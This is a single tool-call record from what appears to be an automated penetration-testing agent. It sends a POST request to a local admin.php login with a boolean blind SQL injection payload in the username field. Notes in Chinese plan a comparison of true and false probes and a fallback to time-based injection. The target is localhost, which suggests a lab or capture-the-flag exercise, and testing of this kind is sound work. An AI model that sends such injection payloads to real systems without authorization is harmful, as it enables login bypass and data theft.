# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 与 true payload 及基线均一致则布尔盲注证伪，转时间盲注","directly_call_identifier":"boolean_false_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' AND '1'='2-- -\u0026password=x123","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/admin.php"},"identifier":"boolean_false_probe","next_movements":[{"content":"发送布尔盲注对照对 '1'='1 / '1'='2 并与失败基线比较差异","id":"boolean_blind_probe","op":"doing"}],"server_name":""}
```

